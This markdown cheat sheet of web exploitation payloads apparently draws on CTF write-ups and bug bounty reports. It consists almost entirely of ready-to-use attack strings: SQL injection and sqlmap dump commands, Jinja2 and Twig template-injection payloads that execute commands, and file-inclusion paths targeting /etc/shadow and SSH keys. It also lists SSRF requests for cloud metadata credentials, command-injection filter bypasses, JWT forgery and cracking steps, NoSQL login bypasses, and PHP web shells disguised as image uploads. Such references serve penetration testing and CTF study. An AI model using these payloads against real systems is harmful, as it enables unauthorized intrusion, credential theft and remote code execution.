# Web Exploitation Cheatsheet
> Derived from CTFtime writeups, HackerOne reports, and 0xdf methodology

---

## SQL Injection

```bash
# Detection
' OR 1=1--
' OR '1'='1
" OR ""="
' UNION SELECT NULL--

# Union-based (find columns)
' UNION SELECT NULL,NULL,NULL--  # increase NULLs until no error
' UNION SELECT 1,2,3--          # see which columns display

# Extract data
' UNION SELECT table_name,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--
' UNION SELECT username,password FROM users--

# Blind Boolean
' AND 1=1--  (true)
' AND 1=2--  (false)
' AND SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a'--

# Blind Time-based
' AND SLEEP(5)--
' AND IF(1=1,SLEEP(5),0)--

# SQLMap
sqlmap -u "http://target/page?id=1" --dbs
sqlmap -u "http://target/page?id=1" -D dbname --tables
sqlmap -u "http://target/page?id=1" -D dbname -T users --dump
sqlmap -r request.txt --batch  # From Burp saved request
```

---

## Server-Side Template Injection (SSTI)

```bash
# Detection payloads
{{7*7}}        → 49 (Jinja2/Twig)
${7*7}         → 49 (Freemarker/Velocity)
#{7*7}         → 49 (Thymeleaf)
<%= 7*7 %>     → 49 (ERB/Ruby)

# Jinja2 RCE (Python/Flask)
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{''.__class__.__mro__[1].__subclasses__()[<index>]('id',shell=True,stdout=-1).communicate()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}

# Twig RCE (PHP)
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

---

## Local File Inclusion (LFI)

```bash
# Basic traversal
../../etc/passwd
....//....//etc/passwd  # Filter bypass

# PHP wrappers
php://filter/convert.base64-encode/resource=index.php
php://input  (POST body becomes PHP code)
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pg==

# Log poisoning → RCE
# 1. Inject PHP into User-Agent
# 2. Include: /var/log/apache2/access.log

# Common files to read
/etc/passwd
/etc/shadow (if readable)
/home/<user>/.ssh/id_rsa
/proc/self/environ
/var/www/html/config.php
```

---

## SSRF (Server-Side Request Forgery)

```bash
# Internal services
http://127.0.0.1:<port>/
http://localhost:<port>/

# Cloud metadata (AWS)
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Bypass filters
http://0x7f000001/           # Hex IP
http://2130706433/           # Decimal IP
http://0177.0.0.1/          # Octal IP
http://[::1]/               # IPv6 localhost
http://127.1/               # Short form

# DNS rebinding
# Use service like rebind.network
```

---

## Command Injection

```bash
# Operators
; id
| id
|| id
& id
&& id
$(id)
`id`

# Bypass spaces
{cat,/etc/passwd}
cat${IFS}/etc/passwd
cat$IFS/etc/passwd
X=$'\x20';cat${X}/etc/passwd

# Bypass blacklists
c'a't /etc/passwd
c""at /etc/passwd
/bin/c?t /etc/passwd
```

---

## JWT Attacks

```bash
# Decode
echo "<token>" | cut -d. -f2 | base64 -d

# None algorithm attack
# Change header to: {"alg":"none","typ":"JWT"}
# Remove signature (keep trailing dot)

# Weak secret brute-force
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
john jwt.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256

# Key confusion (RS256 → HS256)
# Sign with public key as HMAC secret

# jwt_tool
python3 jwt_tool.py <token> -T   # Tamper
python3 jwt_tool.py <token> -C -d /usr/share/wordlists/rockyou.txt  # Crack
```

---

## NoSQL Injection

```bash
# Authentication bypass (MongoDB)
{"username": {"$ne": ""}, "password": {"$ne": ""}}
{"username": "admin", "password": {"$gt": ""}}

# Data extraction
{"username": "admin", "password": {"$regex": "^a"}}  # Character by character
```

---

## File Upload Bypass

```bash
# Extension bypass
.php → .pHp, .php5, .phtml, .php.jpg, .php%00.jpg

# Content-Type bypass
Change to: image/jpeg, image/png

# Magic bytes
GIF89a<?php system($_GET['cmd']); ?>  # GIF header + PHP

# .htaccess upload
AddType application/x-httpd-php .jpg
```
